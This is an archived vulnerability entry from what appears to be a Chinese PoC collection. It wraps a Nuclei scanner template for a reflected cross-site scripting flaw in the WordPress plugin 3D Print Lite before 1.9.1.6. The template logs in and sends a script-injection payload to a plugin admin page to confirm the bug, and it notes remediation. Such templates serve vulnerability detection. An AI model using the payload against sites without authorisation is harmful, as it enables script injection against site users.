---
title: '3d-print-lite-xss: 3D Print Lite < 1.9.1.6 - Reflected Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: 3D Print Lite
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/3d-print-lite-xss.yaml
biupoc_url: https://poc.biu.life/ti/fZ7Rd0EGPA2efTzPJRrbhiTZGGS6qO8ZrDsMFSyuGiw7-_3gG6fRm-sjD1gVJBkcERSLtKgxeKRNsrgCEK1INIRzCbsmJirqHDegxeyHUxisYvqTT6n7JiAsDWLQ
references:
- https://wpscan.com/plugin/3dprint-lite/
- https://sploitus.com/exploit?id=WPEX-ID:5909E225-5756-472E-A2FC-3AC52C7FB909
- https://s4e.io/tools/3d-print-lite-cross-site-scripting-xss
- https://a8cteam5105.wordpress.com/vulnerability/5909e225-5756-472e-a2fc-3ac52c7fb909/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-3dprint-lite-cross-site-scripting-1-9-1-5
- https://nvd.nist.gov/vuln/detail/CVE-2021-4436
- https://wpscan.com/vulnerability/c46ecd0d-a132-4ad6-b936-8acde3a09282/
---

# 3d-print-lite-xss: 3D Print Lite < 1.9.1.6 - Reflected Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fZ7Rd0EGPA2efTzPJRrbhiTZGGS6qO8ZrDsMFSyuGiw7-_3gG6fRm-sjD1gVJBkcERSLtKgxeKRNsrgCEK1INIRzCbsmJirqHDegxeyHUxisYvqTT6n7JiAsDWLQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：3D Print Lite
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The plugin does not sanitise and escape some user input before outputting it back in attributes, leading to Reflected Cross-Site Scripting issues

## PoC

```yaml
id: 3d-print-lite-xss

info:
  name: 3D Print Lite < 1.9.1.6 - Reflected Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The plugin does not sanitise and escape some user input before outputting it back in attributes, leading to Reflected Cross-Site Scripting issues
  remediation: Update to plugin version 1.9.1.6 or latest
  reference:
    - https://wpscan.com/vulnerability/5909e225-5756-472e-a2fc-3ac52c7fb909
    - https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-3dprint-lite-cross-site-scripting-1-9-1-5/
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: 3dprint,lite,authenticated,wpscan,xss,wordpress,wp-plugin,wp,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In
      - |
        GET /wp-admin/admin.php?page=p3dlite_materials&material_text="><script>alert(document.domain)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(content_type_2, "text/html")'
          - 'contains(body_2, "<script>alert(document.domain)</script>")'
          - 'contains(body_2, "3dprint-lite_page_p3dlite_materials")'
        condition: and
# digest: 4a0a00473045022100a21a8d54cf12c56a96f4a97563d3ba6d1a3128a995b7cf32fad65042e71bc29c02206f8d8a9d4fd4a260e8f54448226e04b9cfc3c4e177ada85911639b47f3593eee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_3d-print-lite-xss-3d-print-lite-1-9-1-6-reflected-cross-site-scripting.yaml`](../../pocs/2025/2025_3d-print-lite-xss-3d-print-lite-1-9-1-6-reflected-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/3d-print-lite-xss.yaml
- https://wpscan.com/plugin/3dprint-lite/
- https://sploitus.com/exploit?id=WPEX-ID:5909E225-5756-472E-A2FC-3AC52C7FB909
- https://s4e.io/tools/3d-print-lite-cross-site-scripting-xss
- https://a8cteam5105.wordpress.com/vulnerability/5909e225-5756-472e-a2fc-3ac52c7fb909/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-3dprint-lite-cross-site-scripting-1-9-1-5
- https://nvd.nist.gov/vuln/detail/CVE-2021-4436
- https://wpscan.com/vulnerability/c46ecd0d-a132-4ad6-b936-8acde3a09282/
